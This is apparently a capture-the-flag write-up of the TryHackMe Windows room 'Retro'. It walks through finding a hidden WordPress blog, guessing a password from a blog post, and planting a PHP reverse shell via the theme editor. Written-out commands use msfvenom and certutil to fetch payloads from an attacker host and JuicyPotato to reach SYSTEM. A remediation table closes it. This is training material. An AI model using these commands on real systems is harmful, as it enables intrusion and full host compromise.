# TryHackMe — Retro

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Windows Server
**Hostname:** `RetroWeb`
**Skills:** Directory brute-forcing, OSINT/blog-based credential guessing, WordPress template editing for RCE, RDP access, `SeImpersonatePrivilege` abuse (JuicyPotato)

> This writeup redacts flag-equivalent values, keeping the method visible without handing over the room's answers directly.

## Summary

Retro is an easy-rated Windows room that starts with classic web-based OSINT: a hidden WordPress blog reveals both a username and an unusually explicit password hint, pointing straight at a *Ready Player One*-themed password. Those credentials work for both the WordPress admin panel and direct RDP access. Since the RDP session itself offers no immediately obvious privilege escalation path, the WordPress admin panel is instead used to edit a theme template directly — a standard, built-in WordPress feature that doubles as a PHP code execution primitive for anyone with admin/editor access. The resulting shell runs with `SeImpersonatePrivilege`, exploited with JuicyPotato to reach SYSTEM.

## Enumeration

### Nmap

```
80/tcp   open  http          (IIS)
3389/tcp open  ms-wbt-server (RDP)
```

Port 80 showed the default IIS welcome page. Directory brute-forcing revealed a hidden path:

```
/Retro
```

Browsing it revealed a **blog**. Further brute-forcing within that path revealed:

```
/Retro/wp-login.php
```

confirming the blog was built on **WordPress**.

### Credential Discovery via the Blog

Reading through the blog's posts, the author was identified as **`wade`**. One post, discussing the movie *Ready Player One*, included an unusually direct hint: that Wade's password was the name of his favorite avatar from his favorite movie — a reference to the film's protagonist and his avatar name:

```
parzival
```

## Initial Access

### WordPress & RDP Login

```
wade : parzival
```

These credentials worked for both the WordPress admin login (`/Retro/wp-login.php`) and direct RDP access:

```bash
xfreerdp /v:10.10.222.54 /u:wade /p:parzival /cert:ignore +clipboard /dynamic-resolution /drive:share,/tmp
```

The desktop flag was retrieved from the RDP session. Manual enumeration within the RDP session, however, didn't surface any obvious privilege escalation path.

### WordPress Template Editing → RCE

Since WordPress admin access was also available, and WordPress's built-in **Theme Editor** allows directly editing PHP template files (such as `index.php`) from within the admin panel for any account with sufficient privileges, this functionality was used as a straightforward code execution primitive: editing a template file and saving it causes WordPress to write the new PHP content directly to disk, where it will execute the next time that page is requested.

A Windows-targeted PHP reverse shell was pasted into the active theme's `index.php` via the admin panel's editor. A listener was started on the attacker machine:

```bash
rlwrap nc -lvnp 1337
```

Saving the modified template and then visiting the corresponding front-end page triggered the injected PHP, returning a reverse shell.

## Privilege Escalation

Checking privileges on the resulting shell revealed **`SeImpersonatePrivilege`** enabled — a well-known local privilege escalation vector on Windows, abusable with "Potato"-family exploits to coerce a SYSTEM-level service into authenticating to an attacker-controlled listener, which is then impersonated to spawn a privileged process.

### Preparing the Exploit

A reverse shell payload in batch/PowerShell form was generated with `msfvenom`:

```bash
msfvenom -p cmd/windows/reverse_powershell LHOST=<attacker-ip> LPORT=9999 -o reverse.bat
```

A temporary working directory was created on the target (`C:\temp` or similar), and both the **JuicyPotato** executable and the generated batch file were transferred to the target using a local Python web server and `certutil` (a built-in Windows LOLBin usable for downloading files):

```bash
python3 -m http.server 80
```

```cmd
certutil -urlcache -f http://<attacker-ip>/JuicyPotato.exe JuicyPotato.exe
certutil -urlcache -f http://<attacker-ip>/reverse.bat reverse.bat
```

### Exploitation

A second listener was started to catch the privileged callback:

```bash
rlwrap nc -nvlp 9999
```

JuicyPotato was run, configured to launch the malicious batch file once it successfully coerced and impersonated a SYSTEM-level COM service connection:

```cmd
JuicyPotato.exe -t * -p reverse.bat -l 9002
```

This returned a reverse shell running as **`NT AUTHORITY\SYSTEM`**. The final flag was retrieved from the Administrator's desktop, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Hidden blog discoverable via directory brute-forcing | A WordPress blog was reachable at an undisclosed but guessable path | Restrict or properly secure non-production/internal web content; don't rely on an unlisted path as the only protection |
| Password hint posted publicly | A blog post effectively disclosed the scheme used to derive a user's password | Never post content that narrows down or discloses password composition, even indirectly |
| WordPress Theme Editor left enabled | The built-in theme/plugin file editor was accessible, allowing any sufficiently privileged account to achieve direct code execution | Disable the Theme/Plugin Editor in production (`DISALLOW_FILE_EDIT` in `wp-config.php`); apply file system permissions preventing the web server user from writing to theme/plugin files |
| `SeImpersonatePrivilege` enabled on the web service identity | The account running the web server had this privilege, directly abusable via Potato-family exploits | Apply current Windows patches mitigating known Potato-style exploits; run web server processes under the most restrictive identity/privilege set functionally possible |

## Tools Used

- `nmap` — port/service scanning
- Directory brute-forcing tools (e.g. `gobuster`/`dirb`) — hidden path discovery
- Web browser — blog-based OSINT and WordPress exploitation
- `xfreerdp` — RDP access
- WordPress Theme Editor — RCE via template modification
- `netcat` — reverse shell listeners
- `msfvenom` — payload generation
- `certutil` — in-target payload download
- JuicyPotato — `SeImpersonatePrivilege` abuse for SYSTEM-level privilege escalation
